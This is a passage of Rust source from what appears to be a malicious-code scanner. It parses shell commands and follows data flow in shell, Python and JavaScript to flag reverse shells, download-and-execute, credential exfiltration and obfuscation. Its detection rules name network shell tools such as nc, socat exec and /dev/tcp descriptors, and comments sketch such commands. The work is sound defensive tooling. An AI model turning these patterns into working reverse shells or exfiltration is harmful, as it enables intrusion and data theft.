    fn def_params(&mut self, h: usize, scope: u32) {
        let Some(open) = (h..self.t.len().min(h + 8)).find(|&k| self.punct(k, "(")) else {
            return;
        };
        let close = self.pair[open];
        if close == usize::MAX {
            return;
        }
        for k in open + 1..close {
            if self.ident(k) && matches!(self.v(k - 1), "(" | "," | "*" | "**") {
                self.params.push((k, scope));
            }
        }
    }

    // ------------------------------------------------------------ shell

    fn shell(&mut self) {
        // Each nesting level keeps the start of its simple command, the start
        // of its pipeline, and its own words.
        struct Level {
            cmd: usize,
            pipe: usize,
            words: Vec<usize>,
            redirect: bool,
            /// The pending redirection duplicates a descriptor (`<&`, `>&`).
            dup: bool,
            tcp: bool,
            /// The command reads or writes a descriptor >= 3.
            fd: bool,
            /// Its standard input from the script itself, as a token range: a
            /// here-document body, or a here-string to the end of the command
            /// (`usize::MAX`); the last one wins, as in the shell.
            stdin: Option<(usize, usize)>,
        }
        let n = self.t.len();
        let mut st = vec![Level {
            cmd: 0,
            pipe: 0,
            words: Vec::new(),
            redirect: false,
            dup: false,
            tcp: false,
            fd: false,
            stdin: None,
        }];
        // Here-document bodies by the index of their `<<`: the token range
        // between the lexer's markers.
        let mut bodies: HashMap<usize, (usize, usize)> = HashMap::new();
        let mut open_body: HashMap<usize, usize> = HashMap::new();
        for k in 0..n {
            if self.t[k].kind != Kind::Punct {
                continue;
            }
            if let Some(op) = self
                .v(k)
                .strip_prefix(lex::HEREDOC_BODY)
                .and_then(|o| o.parse().ok())
            {
                open_body.insert(op, k + 1);
            } else if let Some(op) = self
                .v(k)
                .strip_prefix(lex::HEREDOC_END)
                .and_then(|o| o.parse::<usize>().ok())
                && let Some(start) = open_body.remove(&op)
            {
                bodies.insert(op, (start, k));
            }
        }
        // Inside a body at this level: its words are not a command's.
        let mut body_level: Option<(usize, usize)> = None;
        let mut i = 0;
        while i < n {
            let depth = st.len();
            let tk = &self.t[i];
            let v = tk.value.to_string();
            let kind = tk.kind;
            if kind == Kind::Punct {
                let open = OPENERS.contains(&v.as_str())
                    || (v == "`" && self.pair[i] != usize::MAX && self.pair[i] > i);
                let close = matches!(v.as_str(), ")" | "}")
                    || (v == "`" && self.pair[i] != usize::MAX && self.pair[i] < i);
                if open {
                    // A substitution in command position runs its output.
                    if let Some(l) = st.last()
                        && l.words.is_empty()
                        && body_level.is_none_or(|(d, _)| d != depth)
                        && matches!(v.as_str(), "$(" | "`")
                    {
                        let c = self.pair[i];
                        if c != usize::MAX {
                            self.sink(SinkKind::Exec, i, i, c + 1);
                            if let Some(s) = self.sinks.last_mut() {
                                s.shell = true;
                            }
                        }
                    }
                    st.push(Level {
                        cmd: i + 1,
                        pipe: i + 1,
                        words: Vec::new(),
                        redirect: false,
                        dup: false,
                        tcp: false,
                        fd: false,
                        stdin: None,
                    });
                } else if close {
                    if let Some(l) = st.pop() {
                        self.command(l.cmd, i, l.pipe, &l.words, l.tcp, l.fd, l.stdin);
                    }
                    if st.is_empty() {
                        st.push(Level {
                            cmd: i + 1,
                            pipe: i + 1,
                            words: Vec::new(),
                            redirect: false,
                            dup: false,
                            tcp: false,
                            fd: false,
                            stdin: None,
                        });
                    }
                } else if matches!(v.as_str(), "|" | "|&") {
                    if let Some(l) = st.last_mut() {
                        let (cmd, pipe, words, tcp, fd, stdin) = (
                            l.cmd,
                            l.pipe,
                            std::mem::take(&mut l.words),
                            l.tcp,
                            l.fd,
                            l.stdin.take(),
                        );
                        l.cmd = i + 1;
                        l.tcp = false;
                        l.fd = false;
                        self.command(cmd, i, pipe, &words, tcp, fd, stdin);
                    }
                } else if matches!(
                    v.as_str(),
                    ";" | "&&" | "||" | "&" | "\n" | ";;" | ";&" | ";;&"
                ) {
                    if let Some(l) = st.last_mut() {
                        let (cmd, pipe, words, tcp, fd, stdin) = (
                            l.cmd,
                            l.pipe,
                            std::mem::take(&mut l.words),
                            l.tcp,
                            l.fd,
                            l.stdin.take(),
                        );
                        l.cmd = i + 1;
                        l.pipe = i + 1;
                        l.tcp = false;
                        l.fd = false;
                        self.command(cmd, i, pipe, &words, tcp, fd, stdin);
                    }
                } else if let Some(op) = v.strip_prefix(lex::HEREDOC_BODY) {
                    body_level = Some((depth, op.parse().unwrap_or(usize::MAX)));
                } else if v.starts_with(lex::HEREDOC_END) {
                    body_level = None;
                } else if matches!(v.as_str(), "<<" | "<<-")
                    && let Some(l) = st.last_mut()
                {
                    // The delimiter is not an argument; the body comes after
                    // the end of the line, between its markers.
                    l.redirect = true;
                    l.dup = false;
                    l.stdin = bodies.get(&i).copied();
                } else if matches!(
                    v.as_str(),
                    "<" | ">" | ">>" | ">&" | "<&" | "&>" | "&>>" | ">|" | "<<<"
                ) && let Some(l) = st.last_mut()
                {
                    l.redirect = true;
                    l.dup = matches!(v.as_str(), ">&" | "<&");
                    if v == "<<<" {
                        l.stdin = Some((i + 1, usize::MAX));
                    } else if v == "<" {
                        l.stdin = None;
                    }
                }
            } else if kind == Kind::Word
                && let Some(l) = st.last_mut()
            {
                let digits = !v.is_empty() && v.bytes().all(|b| b.is_ascii_digit());
                // `2>&1`, `196<>/dev/tcp/..`: a descriptor number written
                // against its redirection is not an argument.
                let fd_prefix = digits
                    && self.t.get(i + 1).is_some_and(|nx| {
                        nx.kind == Kind::Punct
                            && nx.start == tk.start + v.len()
                            && matches!(nx.value.as_ref(), "<" | ">" | ">>" | ">&" | "<&" | ">|")
                    });
                if l.redirect {
                    l.redirect = false;
                    if v.starts_with("/dev/tcp/") || v.starts_with("/dev/udp/") {
                        l.tcp = true;
                    }
                    if l.dup && digits && v.parse::<u32>().is_ok_and(|d| d >= 3) {
                        l.fd = true;
                    }
                    l.dup = false;
                } else if !(tk.part && v.is_empty())
                    && !fd_prefix
                    && body_level.is_none_or(|(d, _)| d != depth)
                {
                    l.words.push(i);
                }
            }
            i += 1;
        }
        while let Some(l) = st.pop() {
            self.command(l.cmd, n, l.pipe, &l.words, l.tcp, l.fd, l.stdin);
        }
    }

    /// A command that runs the command after it (`env X=1 bash`, `timeout 5
    /// sh`, `sudo -u u bash`, `busybox nc`): the index of that command's
    /// word, past the wrapper's options, their values and its own operands.
    /// `None` when `words[w]` is not a wrapper or nothing follows it (a bare
    /// `env` prints the environment).
    fn skip_wrapper(&self, words: &[usize], w: usize) -> Option<usize> {
        let name = base(self.v(*words.get(w)?)).to_string();
        // Options that take a value, and operands before the command.
        let (with_value, mut operands): (&[&str], usize) = match name.as_str() {
            "env" => (
                &["-u", "--unset", "-C", "--chdir", "-S", "--split-string"],
                0,
            ),
            "sudo" | "doas" => (
                &[
                    "-u", "-g", "-C", "-D", "-h", "-p", "-r", "-t", "-U", "-T", "-R",
                ],
                0,
            ),
            "setsid" | "nohup" | "busybox" | "command" | "builtin" => (&[], 0),
            "exec" => (&["-a"], 0),
            "time" => (&["-f", "-o"], 0),
            "timeout" | "gtimeout" => (&["-s", "--signal", "-k", "--kill-after"], 1),
            "stdbuf" => (&["-i", "-o", "-e"], 0),
            "nice" => (&["-n", "--adjustment"], 0),
            "ionice" => (&["-c", "--class", "-n", "--classdata"], 0),
            "chrt" => (&["-T", "-P", "-D"], 1),
            "taskset" => (&["-c", "--cpu-list"], 1),
            _ => return None,
        };
        let mut k = w + 1;
        while let Some(&t) = words.get(k) {
            let v = self.v(t);
            if v == "--" {
                k += 1;
                break;
            }
            if v.starts_with('-') && v.len() > 1 {
                if name == "taskset" && matches!(v, "-c" | "--cpu-list") {
                    operands = 0;
                }
                if matches!(name.as_str(), "taskset" | "ionice" | "chrt")
                    && matches!(v, "-p" | "--pid")
                {
                    return None;
                }
                k += if with_value.contains(&v) { 2 } else { 1 };
                continue;
            }
            if name == "env" && shell_assignment(v).is_some() {
                k += 1;
                continue;
            }
            break;
        }
        k += operands;
        (k < words.len()).then_some(k)
    }

    /// Judges one simple command: its words (at its own level), its token
    /// range `[cmd, end)`, and the start of its pipeline.
    #[allow(clippy::too_many_arguments)]
    fn command(
        &mut self,
        cmd: usize,
        end: usize,
        pipe: usize,
        words: &[usize],
        tcp: bool,
        fd: bool,
        stdin: Option<(usize, usize)>,
    ) {
        let mut w = 0;
        // Assignments and prefixes before the command name.
        while w < words.len() {
            let k = words[w];
            let v = self.v(k).to_string();
            if let Some(name) = shell_assignment(&v) {
                let next = k + 1;
                let to = if next < self.t.len()
                    && v.ends_with('=')
                    && matches!(self.v(next), "$(" | "`")
                    && self.pair[next] != usize::MAX
                {
                    self.pair[next] + 1
                } else {
                    k + 1
                };
                let id = self.name_id(name);
                self.assigns.push(Assign {
                    seed: 0,
                    lhs: vec![(k, id)],
                    decl: true,
                    global: false,
                    pos: k,
                    from: k,
                    to,
                });
                w += 1;
                continue;
            }
            if let Some(nw) = self.skip_wrapper(words, w) {
                w = nw;
                continue;
            }
            if matches!(
                v.as_str(),
                "export"
                    | "local"
                    | "declare"
                    | "readonly"
                    | "typeset"
                    | "sudo"
                    | "doas"
                    | "command"
                    | "builtin"
                    | "nohup"
                    | "time"
                    | "nice"
                    | "then"
                    | "do"
                    | "else"
                    | "elif"
                    | "if"
                    | "while"
                    | "until"
                    | "!"
                    | "exec"
            ) || (w > 0
                && v.starts_with('-')
                && matches!(
                    self.v(words[w - 1]),
                    "sudo" | "export" | "declare" | "local"
                ))
            {
                w += 1;
                continue;
            }
            break;
        }
        let Some(&nk) = words.get(w) else {
            // `exec 3<>/dev/tcp/host/port`: a descriptor opened to the network.
            if tcp {
                self.rev.tcp_fd = true;
            }
            return;
        };
        let name = base(self.v(nk)).to_string();
        let args: Vec<String> = words[w + 1..]
            .iter()
            .map(|&k| self.v(k).to_string())
            .collect();
        let has = |f: &str| args.iter().any(|a| a == f);
        let short = |c: char| {
            args.iter()
                .any(|a| a.starts_with('-') && !a.starts_with("--") && a.contains(c))
        };
        // Sources.
        if matches!(
            name.as_str(),
            "curl" | "wget" | "fetch" | "aria2c" | "http" | "https" | "lwp-download"
        ) || tcp
        {
            self.bits[nk] |= DOWNLOAD;
        }
        let netcat = matches!(name.as_str(), "nc" | "ncat" | "netcat" | "socat" | "telnet");
        if netcat {
            self.bits[nk] |= DOWNLOAD;
        }
        let decode = (matches!(name.as_str(), "base64" | "base32" | "basenc" | "gbase64")
            && (short('d') || short('D') || has("--decode")))
            || (name == "xxd" && short('r'))
            || (name == "openssl" && (has("enc") || has("base64")) && has("-d"))
            || matches!(
                name.as_str(),
                "gunzip"
                    | "zcat"
                    | "uncompress"
                    | "unxz"
                    | "unlzma"
                    | "bunzip2"
                    | "lzcat"
                    | "xzcat"
                    | "uudecode"
                    | "rev"
            )
            || (matches!(name.as_str(), "gzip" | "xz" | "bzip2" | "zstd" | "lzma")
                && (short('d') || has("--decompress")))
            || (name == "tr" && args.iter().any(|a| a.contains("N-Z") || a.contains("n-z")))
            || (matches!(name.as_str(), "printf" | "echo")
                && words[w + 1..].iter().any(|&k| self.t[k].hidden));
        if decode {
            self.bits[nk] |= DECODE;
        }
        if matches!(name.as_str(), "env" | "printenv") && args.iter().all(|a| a.starts_with('-')) {
            self.bits[nk] |= CRED;
        }
        // Sinks.
        let interp = is_interp(&name);
        let in_pipe = cmd > pipe;
        let positional = args
            .iter()
            .take_while(|a| !matches!(a.as_str(), "-s" | "--"))
            .any(|a| !a.starts_with('-'));
        let mut exec = None;
        if interp && in_pipe && !positional {
            exec = Some((pipe, cmd));
        }
        let inline = interp
            && args.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "-c" | "-e" | "-r" | "--eval" | "-Command" | "-EncodedCommand" | "-enc"
                ) || (a.starts_with('-') && !a.starts_with("--") && a.contains('c') && a.len() <= 4)
            });
        // An interpreter given no script reads one from a here-document
        // or a here-string: that text is its code.
        if interp
            && !positional
            && !inline
            && let Some((from, to)) = stdin
        {
            // A here-string runs to the end of the command; a body has its own end.
            let to = if to == usize::MAX { end.max(from) } else { to };
            exec = Some((from, to));
            // The text it reads: strings and words, a name for each
            // substitution (its output is not known here).
            let mut text = String::new();
            let mut k = from;
            while k < to {
                match self.t[k].kind {
                    Kind::Str | Kind::Word => text.push_str(self.v(k)),
                    Kind::Punct
                        if matches!(self.v(k), "$(" | "`")
                            && self.pair[k] != usize::MAX
                            && self.pair[k] > k =>
                    {
                        text.push('_');
                        k = self.pair[k];
                    }
                    _ => {}
                }
                k += 1;
            }
            self.shell_strings
                .push((from, inline_lang(&name), Some(text)));
        }
        let procsub = (cmd..end).any(|k| self.punct(k, "<("));
        if name == "eval"
            || inline
            || (procsub && (interp || matches!(name.as_str(), "source" | ".")))
        {
            exec = Some((nk + 1, end));
        }
        if let Some((from, to)) = exec {
            self.sink(SinkKind::Exec, nk, from, to);
            if let Some(s) = self.sinks.last_mut() {
                s.shell = true;
            }
        }
        // The code after an interpreter's inline flag, in its language.
        if interp
            && let Some(f) = words[w + 1..]
                .iter()
                .position(|&k| is_inline_flag(self.v(k)))
            && let Some(&code) = words.get(w + 2 + f)
        {
            self.shell_strings.push((code, inline_lang(&name), None));
        }
        // Reverse shells.
        if interp && tcp {
            let at = self.at(nk);
            first(&mut self.sig.reverse_shell, at);
        }
        if interp && fd {
            first(&mut self.rev.fd_interp, nk);
        }
        let exec_flag = (matches!(name.as_str(), "nc" | "netcat" | "ncat")
            && (short('e') || short('c')))
            || args
                .iter()
                .any(|a| matches!(a.as_str(), "--exec" | "--sh-exec" | "--lua-exec"));
        let socat_exec = name == "socat" && {
            let low: Vec<String> = args.iter().map(|a| a.to_ascii_lowercase()).collect();
            low.iter()
                .any(|a| a.contains("exec:") || a.contains("system:"))
                && low.iter().any(|a| {
                    ["tcp", "udp", "openssl", "sctp"]
                        .iter()
                        .any(|p| a.contains(p))
                })
        };
        if (netcat && exec_flag) || socat_exec {
            let at = self.at(nk);
            first(&mut self.sig.reverse_shell, at);
        }
        let net_client = netcat || (name == "openssl" && has("s_client"));
        let reads_stdin = interp && !positional;
        if net_client || reads_stdin {
            let e = self.rev.pipes.entry(pipe).or_default();
            e.1 |= net_client;
            if reads_stdin && e.0.is_none() {
                e.0 = Some(nk);
            }
        }
        let send = (name == "curl"
            && args.iter().any(|a| {
                matches!(
                    a.as_str(),
                    "-d" | "--data"
                        | "--data-binary"
                        | "--data-raw"
                        | "--data-urlencode"
                        | "-F"
                        | "--form"
                        | "-T"
                        | "--upload-file"
                        | "--json"
                ) || a.starts_with("--data")
                    || a.starts_with("-d")
                    || a.starts_with("-F")
            }))
            || (name == "wget"
                && args
                    .iter()
                    .any(|a| a.starts_with("--post-") || a.starts_with("--body-")))
            || netcat
            || tcp;
        if send {
            self.sink(SinkKind::Send, nk, pipe, end);
        }
    }

    // ------------------------------------------------------------ flow

    fn resolve(
        &mut self,
        bind: &HashMap<(u32, u32), usize>,
        name: u32,
        scope: u32,
    ) -> Result<Option<usize>, Error> {
        let mut s = scope;
        loop {
            if let Some(&b) = bind.get(&(name, s)) {
                return Ok(Some(b));
            }
            if s == ROOT {
                return Ok(None);
            }
            self.charge(1)?;
            s = self.parent.get(&s).copied().unwrap_or(ROOT);
        }
    }

    /// Follows values through the file. Each pass goes forward in text
    /// order: an assignment reads the names bound before it, so a name
    /// tainted later does not reach an earlier use. What a function returns
    /// is learned in one pass and given to its calls in the next (a call
    /// may come before the definition), up to three passes. Each pass after
    /// the first adds the per-token share of the budget again, so the bound
    /// stays linear in the size of the file.
    fn flow(&mut self) -> Result<(), Error> {
        let params = std::mem::take(&mut self.params);
        let mut fn_bits: HashMap<(u32, u32), u64> = HashMap::new();
        for pass in 0..3 {
            if pass > 0 {
                self.budget = self.budget.saturating_add(PER_TOKEN * self.t.len());
            }
            let ret = self.flow_pass(&params, &fn_bits)?;
            let mut changed = false;
            let mut scopes: Vec<(u32, u64)> = ret.into_iter().filter(|&(_, b)| b != 0).collect();
            scopes.sort_unstable();
            for (scope, b) in scopes {
                if let Some(&nt) = self.fname.get(&scope) {
                    let v = self.v(nt).to_string();
                    let id = self.name_id(&v);
                    let parent = self.parent.get(&scope).copied().unwrap_or(ROOT);
                    let e = fn_bits.entry((id, parent)).or_default();
                    changed |= *e | b != *e;
                    *e |= b;
                }
                if let Some(&k) = self.iife.get(&scope) {
                    changed |= self.bits[k] | b != self.bits[k];
                    self.bits[k] |= b;
                }
            }
            if !changed {
                break;
            }
        }
        self.exports(&fn_bits);
        Ok(())
    }

    /// JavaScript that is not CommonJS: the names it exports, by local name.
    /// `None` for Python and CommonJS, where every top-level name is visible.
    fn esm_exports(&self) -> Option<HashMap<String, Vec<String>>> {
        if !matches!(self.lang, Lang::Js { .. }) {
            return None;
        }
        let n = self.t.len();
        let dot = |i: usize| i > 0 && matches!(self.v(i - 1), "." | "?.");
        let cjs = (0..n).any(|i| {
            self.ident(i)
                && ((self.v(i) == "module" && self.punct(i + 1, ".") && self.v(i + 2) == "exports")
                    || (self.v(i) == "exports" && self.punct(i + 1, ".") && !dot(i)))
        });
        if cjs {
            return None;
        }
        let mut named: HashMap<String, Vec<String>> = HashMap::new();
        let mut add = |local: &str, exported: &str| {
            named
                .entry(local.to_string())
                .or_default()
                .push(exported.to_string())
        };
        for i in 0..n {
            if !(self.ident(i) && self.v(i) == "export" && self.stmt_start(i)) {
                continue;
            }
            let mut k = i + 1;
            match self.v(k) {
                "const" | "let" | "var" => {
                    k += 1;
                    if matches!(self.v(k), "{" | "[") && self.pair[k] != usize::MAX {
                        for j in k + 1..self.pair[k] {
                            if self.ident(j) && !self.punct(j + 1, ":") {
                                add(self.v(j), self.v(j));
                            }
                        }
                    } else if self.ident(k) {
                        add(self.v(k), self.v(k));
                    }
                }
                "async" | "function" | "class" => {
                    while matches!(self.v(k), "async" | "function" | "class" | "*") {
                        k += 1;
                    }
                    if self.ident(k) {
                        add(self.v(k), self.v(k));
                    }
                }
                "{" if self.pair[k] != usize::MAX => {
                    let c = self.pair[k];
                    let from = self.v(c + 1) == "from";
                    let mut j = k + 1;
                    while j < c {
                        if self.ident(j) {
                            let alias = self.v(j + 1) == "as" && self.ident(j + 2);
                            let exported = if alias { self.v(j + 2) } else { self.v(j) };
                            // `export { a as b } from`: the binding is `b`.
                            let local = if from { exported } else { self.v(j) };
                            add(local, exported);
                            j += if alias { 3 } else { 1 };
                        } else {
                            j += 1;
                        }
                    }
                }
                _ => {}
            }
        }
        Some(named)
    }

    /// Top-level names with decoded or downloaded data, or with names of
    /// other modules, as another module may import them (D0-OBF-005).
    fn exports(&mut self, fn_bits: &HashMap<(u32, u32), u64>) {
        if !matches!(self.lang, Lang::Python | Lang::Js { .. }) {
            return;
        }
        const MASK: u64 = DECODE | DOWNLOAD | SLOTS;
        let mut rev = vec![String::new(); self.names.len()];
        for (s, &id) in &self.names {
            if let Some(slot) = rev.get_mut(id as usize) {
                slot.clone_from(s);
            }
        }
        let named = self.esm_exports();
        let mut out: std::collections::BTreeMap<String, u64> = std::collections::BTreeMap::new();
        let root = std::mem::take(&mut self.root);
        let fns = fn_bits
            .iter()
            .filter(|((_, s), _)| *s == ROOT)
            .map(|(&(id, _), &b)| (id, b));
        for (id, b) in root.iter().copied().chain(fns) {
            let Some(name) = rev.get(id as usize) else {
                continue;
            };
            let key = if name == "module.exports" {
                "*".to_string()
            } else if let Some(x) = name.strip_prefix("exports.") {
                x.to_string()
            } else if name.contains('.') {
                continue;
            } else if let Some(named) = &named {
                // An ES module gives only what it declares with `export`.
                for e in named.get(name.as_str()).into_iter().flatten() {
                    if b & MASK != 0 {
                        *out.entry(e.clone()).or_default() |= b & MASK;
                    }
                }
                continue;
            } else {
                name.clone()
            };
            if b & MASK != 0 {
                *out.entry(key).or_default() |= b & MASK;
            }
        }
        // `export default <expression>`, an anonymous default function.
        if let Some(&id) = self.names.get("default") {
            let b = root.iter().filter(|r| r.0 == id).fold(0, |a, r| a | r.1)
                | fn_bits.get(&(id, ROOT)).copied().unwrap_or(0);
            if b & MASK != 0 && matches!(self.lang, Lang::Js { .. }) {
                *out.entry("default".to_string()).or_default() |= b & MASK;
            }
        }
        // `export default x`, `export default function f`.
        if matches!(self.lang, Lang::Js { .. }) {
            for i in 0..self.t.len() {
                if self.v(i) == "export" && self.v(i + 1) == "default" {
                    let mut k = i + 2;
                    while matches!(self.v(k), "async" | "function" | "class" | "*") {
                        k += 1;
                    }
                    if self.ident(k) {
                        let id = self.names.get(self.v(k)).copied();
                        let b = id.map_or(0, |id| {
                            root.iter().filter(|r| r.0 == id).fold(0, |a, r| a | r.1)
                                | fn_bits.get(&(id, ROOT)).copied().unwrap_or(0)
                        });
                        if b & MASK != 0 {
                            *out.entry("default".to_string()).or_default() |= b & MASK;
                        }
                    }
                }
            }
        }
        self.root = root;
        self.sig.exports = out.into_iter().collect();
    }

    /// The bits a function named `name`, seen from `scope`, returns.
    fn resolve_fn(
        &mut self,
        fn_bits: &HashMap<(u32, u32), u64>,
        name: u32,
        scope: u32,
    ) -> Result<u64, Error> {
        let mut s = scope;
        loop {
            if let Some(&b) = fn_bits.get(&(name, s)) {
                return Ok(b);
            }
            if s == ROOT {
                return Ok(0);
            }
            self.charge(1)?;
            s = self.parent.get(&s).copied().unwrap_or(ROOT);
        }
    }

    /// Bits of the values in `[from, to)`: source tokens and names of the
    /// range's own function scope (a function defined inside an argument or
    /// a right-hand side is not data: `useCallback(() => fetch(u))`).
    fn range_bits(
        &mut self,
        bitpos: &[usize],
        bind: &HashMap<(u32, u32), usize>,
        bbits: &[u64],
        fn_bits: &HashMap<(u32, u32), u64>,
        (from, to): (usize, usize),
    ) -> Result<u64, Error> {
        let own = self.scope.get(from).copied().unwrap_or(ROOT);
        let mut b = 0u64;
        let pa = bitpos.partition_point(|&k| k < from);
        let pb = bitpos.partition_point(|&k| k < to).max(pa);
        self.charge(pb - pa)?;
        for &k in &bitpos[pa..pb] {
            if self.scope[k] == own && !self.inert[k] {
                b |= self.bits[k];
            }
        }
        let (ra, rb) = self.refs_in(from, to);
        self.charge(rb - ra + 1)?;
        for r in ra..rb {
            let (tok, name) = self.refs[r];
            let scope = self.scope[tok];
            if scope != own || self.inert[tok] {
                continue;
            }
            if let Some(x) = self.resolve(bind, name, scope)? {
                b |= bbits[x];
            }
            // A call of a function that returns tainted data.
            if !fn_bits.is_empty() && self.punct(tok + 1, "(") {
                b |= self.resolve_fn(fn_bits, name, scope)?;
            }
        }
        Ok(b)
    }

    /// One forward pass; returns what each function scope returns.
    fn flow_pass(
        &mut self,
        params: &[(usize, u32)],
        fn_bits: &HashMap<(u32, u32), u64>,
    ) -> Result<HashMap<u32, u64>, Error> {
        let n = self.t.len();
        let bitpos: Vec<usize> = (0..n).filter(|&k| self.bits[k] != 0).collect();
        let mut bind: HashMap<(u32, u32), usize> = HashMap::new();
        let mut bbits: Vec<u64> = Vec::new();
        for &(k, scope) in params {
            let v = self.v(k).to_string();
            let id = self.name_id(&v);
            bind.entry((id, scope)).or_insert_with(|| {
                bbits.push(0);
                bbits.len() - 1
            });
        }
        // Events in text order: 0 assignment, 1 sink, 2 return.
        let mut events: Vec<(usize, u8, usize)> = Vec::new();
        for (ai, a) in self.assigns.iter().enumerate() {
            events.push((a.pos, 0, ai));
        }
        for (si, s) in self.sinks.iter().enumerate() {
            events.push((s.at, 1, si));
        }
        for (ri, r) in self.rets.iter().enumerate() {
            events.push((r.1, 2, ri));
        }
        events.sort_unstable();
        let mut any_cred = self.bits.iter().any(|b| b & CRED != 0);
        let mut hits = Vec::new();
        let mut ret: HashMap<u32, u64> = HashMap::new();
        for (_, kind, idx) in events {
            let range = match kind {
                0 => (self.assigns[idx].from, self.assigns[idx].to),
                1 => (self.sinks[idx].from, self.sinks[idx].to),
                _ => (self.rets[idx].1, self.rets[idx].2),
            };
            let mut b = self.range_bits(&bitpos, &bind, &bbits, fn_bits, range)?;
            if kind == 0 {
                b |= self.assigns[idx].seed;
            }
            if kind == 1 {
                let s = &self.sinks[idx];
                hits.push((s.kind, s.shell, self.at(s.at), b));
                continue;
            }
            if kind == 2 {
                *ret.entry(self.rets[idx].0).or_default() |= b;
                continue;
            }
            let lhs = self.assigns[idx].lhs.clone();
            let (decl, global) = (self.assigns[idx].decl, self.assigns[idx].global);
            for (tok, name) in lhs {
                let scope = if global { ROOT } else { self.scope[tok] };
                let found = if decl || global {
                    bind.get(&(name, scope)).copied()
                } else {
                    self.resolve(&bind, name, scope)?
                };
                let x = found.unwrap_or_else(|| {
                    bbits.push(0);
                    let x = bbits.len() - 1;
                    bind.insert((name, scope), x);
                    x
                });
                bbits[x] |= b;
                any_cred |= b & CRED != 0;
            }
        }
        self.root = bind
            .iter()
            .filter(|((_, s), _)| *s == ROOT)
            .map(|(&(id, _), &x)| (id, bbits[x]))
            .collect();
        self.root.sort_unstable();
        self.sig.sink_slots.clear();
        for (kind, shell, at, b) in hits {
            match kind {
                SinkKind::Exec => {
                    if b & SLOTS != 0 {
                        self.sig.sink_slots.push((at, b & SLOTS));
                    }
                    if b & DECODE != 0 {
                        first(&mut self.sig.exec_decoded, at);
                    }
                    if b & DOWNLOAD != 0 {
                        if shell && self.lang == Lang::Shell {
                            first(&mut self.sig.shell_exec_downloaded, at);
                        } else {
                            first(&mut self.sig.exec_downloaded, at);
                        }
                    }
                }
                SinkKind::Pickle => {
                    if b & (DECODE | DOWNLOAD) != 0 {
                        first(&mut self.sig.pickle_decoded, at);
                    }
                }
                SinkKind::Send => {
                    if b & CRED != 0 {
                        first(&mut self.sig.send_cred, at);
                    }
                    if any_cred {
                        first(&mut self.sig.cred_and_net, at);
                    }
                }
            }
        }
        Ok(ret)
    }

    // ------------------------------------------------------------ strings

    fn strings(&mut self) {
        let mut hidden_strings = 0;
        let mut obf_ids: std::collections::HashSet<&str> = std::collections::HashSet::new();
        let mut jsfuck_run = 0usize;
        for i in 0..self.t.len() {
            let tk = &self.t[i];
            let at = tk.start;
            match tk.kind {
                Kind::Str | Kind::Word => {
                    if !tk.part && is_blob(&tk.value) {
                        first(&mut self.sig.blob, at);
                    }
                    if let Some(kind) = endpoint(&tk.value)
                        && self.sig.endpoint.is_none_or(|(o, _)| at < o)
                    {
                        self.sig.endpoint = Some((at, kind));
                    }
                    if tk.kind == Kind::Str && tk.hidden && tk.value.chars().count() >= 4 {
                        hidden_strings += 1;
                        if hidden_strings == 10 {
                            obf(&mut self.sig, at, "escaped-strings");
                        }
                    }
                    if tk.kind == Kind::Word && tk.hidden && SHELL_DANGER.contains(&base(&tk.value))
                    {
                        first(&mut self.sig.hidden_name, at);
                    }
                }
                Kind::Ident => {
                    if tk.hidden {
                        obf(&mut self.sig, at, "hidden-identifier");
                        let danger = match self.lang {
                            Lang::Python => PY_DANGER.contains(&tk.value.as_ref()),
                            Lang::Js { .. } => JS_DANGER.contains(&tk.value.as_ref()),
                            _ => false,
                        };
                        if danger {
                            first(&mut self.sig.hidden_name, at);
                        }
                    }
                    let v = tk.value.as_ref();
                    if let Some(h) = v.strip_prefix("_0x")
                        && h.len() >= 4
                        && h.bytes().all(|b| b.is_ascii_hexdigit())
                    {
                        obf_ids.insert(v);
                        if obf_ids.len() == 10 {
                            obf(&mut self.sig, at, "javascript-obfuscator");
                        }
                    }
                    if matches!(v, "__pyarmor__" | "pyarmor_runtime" | "__pyarmor_enter__") {
                        obf(&mut self.sig, at, "pyarmor");
                    }
                    if v == "eval"
                        && self.punct(i + 1, "(")
                        && self.v(i + 2) == "function"
                        && self.punct(i + 3, "(")
                        && (4..=14)
                            .step_by(2)
                            .zip(["p", "a", "c", "k", "e"])
                            .all(|(o, l)| self.v(i + o) == l)
                    {
                        obf(&mut self.sig, at, "packer");
                    }
                }
                _ => {}
            }
            let fuck = tk.kind == Kind::Punct
                && matches!(tk.value.as_ref(), "[" | "]" | "(" | ")" | "!" | "+" | "++");
            jsfuck_run = if fuck { jsfuck_run + 1 } else { 0 };
            if jsfuck_run == 500 {
                obf(&mut self.sig, at, "jsfuck");
            }
        }
    }

    /// Plain names looked up dynamically: `getattr(builtins, 'exec')`,
    /// `globals()['eval']`, `window['eval']`, `.constructor.constructor`.
    fn lookups(&mut self) {
        let n = self.t.len();
        for i in 0..n {
            match self.lang {
                Lang::Python => {
                    if self.v(i) == "getattr"
                        && self.punct(i + 1, "(")
                        && matches!(
                            self.v(i + 2),
                            "builtins"
                                | "__builtins__"
                                | "os"
                                | "subprocess"
                                | "importlib"
                                | "pty"
                                | "marshal"
                        )
                        && self.punct(i + 3, ",")
                        && self.t.get(i + 4).is_some_and(|t| t.kind == Kind::Str)
                        && PY_DANGER.contains(&self.v(i + 4))
                    {
                        {
                            let at = self.at(i);
                            obf(&mut self.sig, at, "dynamic-lookup");
                        }
                    }
                    if self.punct(i, "[")
                        && self.t.get(i + 1).is_some_and(|t| t.kind == Kind::Str)
                        && PY_DANGER.contains(&self.v(i + 1))
                        && i > 0
                    {
                        let obj = if self.punct(i - 1, ")") {
                            let o = self.pair[i - 1];
                            if o != usize::MAX && o > 0 {
                                self.v(o - 1)
                            } else {
                                ""
                            }
                        } else {
                            self.v(i - 1)
                        };
                        if matches!(
                            obj,
                            "globals" | "locals" | "vars" | "__builtins__" | "__dict__" | "modules"
                        ) {
                            {
                                let at = self.at(i);
                                obf(&mut self.sig, at, "dynamic-lookup");
                            }
                        }
                    }
                }
                Lang::Js { .. } => {
                    if self.punct(i, "[")
                        && i > 0
                        && matches!(
                            self.v(i - 1),
                            "window"
                                | "global"
                                | "globalThis"
                                | "self"
                                | "top"
                                | "parent"
                                | "frames"
                                | "this"
                        )
                        && self.t.get(i + 1).is_some_and(|t| t.kind == Kind::Str)
                        && JS_DANGER.contains(&self.v(i + 1))
                        && self.punct(i + 2, "]")
                    {
                        {
                            let at = self.at(i);
                            obf(&mut self.sig, at, "dynamic-lookup");
                        }
                    }
                    let ctor = |a: &Self, k: usize| {
                        a.v(k) == "constructor"
                            || (a.punct(k, "[")
